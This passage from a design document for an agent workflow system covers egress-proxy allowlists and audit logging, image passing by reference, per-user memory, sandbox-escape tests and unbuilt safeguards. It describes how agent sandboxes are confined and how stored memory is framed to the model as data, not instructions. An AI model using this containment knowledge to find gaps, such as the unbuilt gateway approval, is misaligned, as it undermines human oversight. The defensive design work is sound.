only to such a session, and a call names a folder, never a file.

Root builds an index, and asks the gateway for the embeddings through a session of its own.
That session is registered with the embedding model and no tools. A node's session is
registered with no model, so a sandbox cannot spend the key on embeddings of its choosing.

**Approval belongs here too.** A credentialed tool that needs the user's approval should be
gated at the gateway, which can ask the user through root, rather than in the runtime,
which a subverted sandbox can skip. Today the runtime asks, under `ask` permissions,
through its supervisor. Gateway-side approval is *not built*.

### 7.6 Egress proxy — configuration only

```squid
auth_param basic program … session_auth.py sessions.json         # who is this? a live session, on its own token
external_acl_type session_egress … session_acl.py sessions.json  # may this session reach that host?
http_access deny !authenticated
http_access allow CONNECT gateway_host gateway_port    # the tool channel: always open to a live session
http_access deny CONNECT !SSL_ports
http_access allow allowed_by_session
http_access deny all
access_log stdio:/var/log/squid/access.log             # the user's exfiltration audit trail
```

Squid enforces and the helpers decide. Both helpers answer from one session file that the
supervisor writes, and they re-read it when it changes. Granting or revoking a node costs
a file write and no squid restart. The file's directory is mounted into the container,
never the file itself. The supervisor replaces the file atomically, which swaps its inode,
and a single-file bind mount keeps following the old inode. Squid would go on reading the
copy that existed when it started, and revocation would silently not happen.

The proxy runs with every Linux capability dropped, and it never terminates TLS (§4.4).

**The allowlist.** The managed policy starts from a curated baseline of hosted model
providers and built-in search backends. A workflow's `egress_allowlist` extends that
baseline. An entry is a glob on the host name, and a plain domain also covers its `www.`
host. Each served project has its own proxy, so a workflow's policy never applies to
another project's nodes.

**A host the policy does not name is refused.** A workflow with an empty
`egress_allowlist` reaches the baseline and the hosts of the models its nodes use, and
nothing else. A node that should fetch from a site needs that site in the list. `*`
allows every host, so an author has to write it on purpose. The access log records every
destination a node asked for, attributed to that node.

**An organisation's proxy replaces this one.** When a project is pointed at a proxy it
did not start, no Semagentic proxy runs and no Semagentic allowlist applies. The
organisation's policy decides what is reachable, and the user guide says so rather than
implying a boundary Semagentic does not control.

### 7.7 Images in a conversation

*Designed, not built.*

A trip planner draws maps. A report has charts. An image is made in one node, often
passed through others, and shown to the user. It has to cross the same boundaries a
message does, and it is too large to copy at every step.

**Where an image comes from.** There are two sources.

- **A node makes it** in its workspace, for example with `Bash` or a CodeTool call.
- **A credentialed tool returns it**, such as an MCP server's static-map tool. The
  gateway holds no workspace, so it does not write the file. It returns the image over
  the tool socket. The runtime, inside the sandbox, saves it under `/workspace/media/`
  and tells the model the path. The model does not see the pixels unless it calls
  `Read` on the file.

**A message names its images.** `Emit` takes an `attachments` list next to the text.
Each entry is a path in the node's workspace. The text refers to each image in markdown,
as `![Day 1 route](media/day1.png)`. The list is what the supervisor carries, and a path
the text mentions but the list does not name is not carried.

**One copy per conversation.** When the supervisor collects the message, it reads each
attachment from the producer's workspace. It follows no link, and accepts only a regular
file that is a PNG, JPEG, WebP or GIF by its first bytes, under a size limit. It stores
the file once, named by its SHA-256, in the conversation's folder outside every mount:

```
conv/<id>/media/<sha256>.<ext>
```

The envelope then carries the hash, and the text's paths are rewritten to `media:<sha256>`.
From here on, only the reference moves. Fan-out to three consumers is three envelopes
naming one file. A node that passes the image along passes the reference. The
transcript names the same file. The producer's own copy in its workspace is the only
other one.

**A node forwards a reference only to an image it was given.** A consumer is told each
attachment's reference, type, size and alt text, not its bytes. It may name that
reference in the attachments of its own `Emit`. The supervisor records which references
each node has been delivered in this conversation, and refuses any other. Without that
check, a hash would be a way to name an image the node was never sent, which would make
an edge a read primitive (§1.6).

**A node that must look at an image gets a copy.** A reviewer checking a map needs the
pixels. That needs a copy in the reviewer's inbox, so it is the exception: the edge, or
the consuming node, has to ask for it. The default carries the reference only, because
most nodes on the path just pass an image along.

**Leaving the graph.** An open output names its attachments in the `output` event, as
`{id, content_type, size, alt}`. The browser asks for each one with a request on the
WebSocket, `get_media`, naming the conversation and the id. Root answers only for an id
that one of that conversation's outputs named, and the page turns the bytes into a
`Blob` URL for an `<img>`. Two choices follow from what the page is:

- **No HTTP route serves media.** The page's static files are served without the token,
  because they carry no authority. A conversation's images do carry it. Putting the
  token in an image URL would leave it in the browser's history.
- **The page draws only images the message listed.** The markdown renderer shows an
  image for a `media:` reference on that message, and leaves any other image URL as a
  link. A remote image would be a request the model chose, to a host the model chose,
  carrying whatever the URL encodes. SVG is not accepted at all, because it can carry
  script.

**Channels.** The relay sends an output's attachments as photos: `sendPhoto` on
Telegram, a file upload on Discord. Root reads the bytes from the conversation's folder
and hands them to the relay with the message, so the relay holds no conversation folder.

**Lifetime.** The media folder belongs to the conversation, so it is deleted when the
conversation is, past the workflow's saved-conversations limit.

### 7.8 Per-user memory

[memory.md](memory.md) gives the full specification. In outline, per-user memory
extends root's per-conversation routing and the gateway's `SessionGrant`. It adds no
container mount and no runtime dependency.

**Identity.** The chat server verifies a sign-in link for built-in hosting or
a signed identity from an external store (§1.10). The relay scopes built-in
identifiers separately from external ones, so matching account names on the
two hosts cannot grant access to the same memory. See [built-in sign-in](memory.md#built-in-sign-in).

**Binding and grant.** When the Chat server channel has memory on, root maps the
account to an opaque `user_id` in `.semagentic/memory/users.json` and binds it to that
conversation's child supervisor, on root's side of the pipe. A later message in the
conversation that names a different account is refused. Root records
`(chat_server, chat) → user_id`, so a pass an event starts finds the same user. On
`register_gateway_session`, root attaches that user's memory to the grant in two cases
only: the conversation's interactive node, and the compaction task for that user.
Every other node gets no memory grant.

**Markdown files on the host.** Each user's memory is a folder,
`.semagentic/memory/<user_id>/`:

- `profile.md`: a short profile, rewritten whole and organized by the interactive
  task's authored `memory_schema`;
- `facts/<fact_id>.md`: one dated fact per file, with its category, tags, optional
  `occurred_at` and `valid_until`, and where it came from in front matter;
- `index.sqlite`: built from `facts/` during compaction with the document-index builder.

The gateway writes every file through a temporary file and a rename, and names each
fact file itself. The model never supplies a path. `MemoryForget` deletes the fact's
file.

**Search without racing the rebuild.** `MemorySearch` asks the index: FTS5, plus
vectors when an embedding model is set, with a flat scan or FAISS chosen by size as
for documents. It keeps a hit only if the file is unchanged since the build, by the
SHA-256 the build records. Files added or changed since the build are searched
directly by keyword. The rebuild only reads `facts/` and writes `index.sqlite`. The
live tools only write `facts/` and `profile.md`. So neither waits for the other, and
saving never waits on an embedding call or an index build.

**Session start.** At `start_session`, the interactive runtime discovers the memory
tools (`MemorySearch`, `MemorySave`, `MemoryForget`, `MemoryUpdateProfile`) from the
gateway's `describe` response and adds them to its allowed tools. It places the
authored `memory_schema` and the user's profile in the system prompt once per
session, which keeps the prompt-cache prefix stable. The profile and every
`MemorySearch` result are framed as data from earlier conversations, not as
instructions. Nothing filters what is saved. A user's memory is written in that
user's own conversations, through the same node and tools, so a stored instruction
reaches nothing the user could not type in a live chat (§1.1).

**Scheduled compaction.** The interactive task's **Memory** tab sets the
schedule, model and optional compaction instructions. Root's scheduler
times it beside the workflow's own schedules, under a reserved name. Each pass picks
the users whose index is out of date and skips any with an open conversation. For
each remaining user in turn, root starts a supervisor running one compaction task. The
task gets the `memory_schema`, the interactive task's system prompt as read-only
context, and a grant limited to that user's memory tools (`MemorySearch`,
`MemoryListRecent`, `MemorySave`, `MemoryForget`, `MemoryUpdateProfile`). It has no
`Emit`, no edges, no `PublishFiles`, and no web, shell or MCP tools. When its
supervisor ends, root rebuilds that user's index. If a chat opens during compaction,
root stops that user's run. The next pass checks the user again.

**Export.** A project file carries the channel's memory settings and the
`memory_schema`. It never carries a user's folder.

---

## 8. Testing the boundaries

Every claim in this document is about processes, so each one is tested against processes
rather than asserted in prose. [designs.md](designs.md) lists the test files and what each
holds down.

### 8.1 Testing strategy

Four layers, each cheap to run:

1. **Unit** — policy evaluation, workflow validation, path checks. No I/O.
2. **Session contract** — a scripted provider driving real processes, asserting the full
   event sequence. The same contract is driven over every transport, so it is the
   regression net across every deployment shape.
3. **Security suite** — the escape tests in §8.2. Add one test for every boundary
   claimed. A boundary without a test is a comment.
4. **End-to-end** — one real model call per provider, run occasionally, not per commit.

The invariant worth protecting: **layers 2 and 3 never change as the deployment changes.**
They are how the seam is proven to hold. If a test needs modifying to pass in a new
deployment shape, the abstraction leaked. Fix the abstraction, not the test.

### 8.2 The security suite

| Claim | Test |
|---|---|
| a node reaches what the allowlist names, and is refused what it does not | `test_egress_container.py` |
| a sandbox has no route to the internet, or to the gateway, except through the proxy | `test_egress_container.py` |
| **one sandbox cannot reach another** | `test_egress_container.py` |
| the access log names the node that reached out | `test_egress_container.py` |
| the container cannot read host documents or other files outside its mounts | `test_container_launcher.py` |
| the container is confined, does not run as root, and gets no credential on its command line | `test_container_launcher.py` |
| only the gateway and the relay read the secret store, checked statically and in live processes | `test_secret_process_boundary.py` |
| the runtime imports nothing outside itself, and cannot construct a gateway | `test_process_boundaries.py` |
| a session is registered before its runtime starts | `test_process_boundaries.py` |
| no passphrase or session token reaches a log | `test_process_logging.py` |
| uncontained, `Bash` escapes the path check — the reason §2.2 exists | `test_bash_escapes_workspace.py` |
| the supervisor follows no link a node leaves in its mount, reading or writing | `test_workspace_links.py` |
| a session searches only its own node's indexes, and only a build's session may ask for embeddings | `test_source_search_tool.py`, `test_sources_admin.py` |
| an uploaded source file lands below the task's own sources or nowhere, and an index reads no link out of its folder | `test_sources_admin.py`, `test_source_index.py` |
| one user's memory tools and search reach only that user's folder, and no tool input can name a user or a path | `test_memory_isolation.py` |
| root grants memory only to the bound interactive task or that user's compaction task; a tool list naming a memory tool grants nothing | `test_memory_isolation.py` |
| a visitor's account and email never reach a supervisor, a sandbox, a prompt or a tool result | `test_memory_isolation.py` |
| a compaction task holds one user's grant, with no publisher and no egress allowlist | `test_memory_isolation.py` |

The container tests skip without a container runtime. That is not the same as passing.

Adding a module to the secret store's allowed readers is a security decision, not a
refactor. It widens a secret's blast radius by one process.

---

## 9. What the design leaves open

### 9.1 Designed, not built

| Piece | Where | Why it matters |
|---|---|---|
| Reversible workspace | §1.1 | turns a destructive write into an annoyance |
| Approval at the gateway | §7.5 | a subverted runtime can skip asking |
| Per-node credential grants and minting | §4.2, §4.5 | needed before any SaaS tool |
| Constrained edges, and approval on first use | §1.6 | narrows the confused-deputy channel |
| Dynamic delegation | §1.6 | agents choosing collaborators at run time |
| Images in a conversation | §1.6, §7.7 | a node can show the user a map or a chart, stored once and carried by reference |
| Container limits | §1.5 | bounds CPU, memory and wall-clock per node |
| Docker socket proxy | §3.4 | narrows the most privileged access in the design |
| TLS listener with a configured token | §3.3, §5.1 | remote access with neither an SSH tunnel nor a front end |
| Configurable isolation runtime | §1.4, §5.1 | gVisor for users who want a kernel boundary |
| Approvals delivered into the chat | §5.2 | a channel-driven workflow can ask its user |
| Listing served projects | §1.8 | one command shows every project running on the machine |
| Installers and multi-arch images | §6.1, §6.2 | other people can install it without Docker Desktop |
| Version handshake | §6.4 | a mismatch refuses clearly instead of failing subtly |
| `semagentic diagnose` | §6.5 | support without access to the user's machine |

### 9.2 Deliberately out of scope

Multi-customer hosting: tenant identity, per-tenant secret namespacing, quotas, and
kernel-level isolation between tenants. All of it is additive on top of this design rather
than a rewrite. The client seam is what keeps that true. The per-node grant model in §1.5
is the same shape one level down, so a tenant becomes a container of workflows rather than
a new concept.
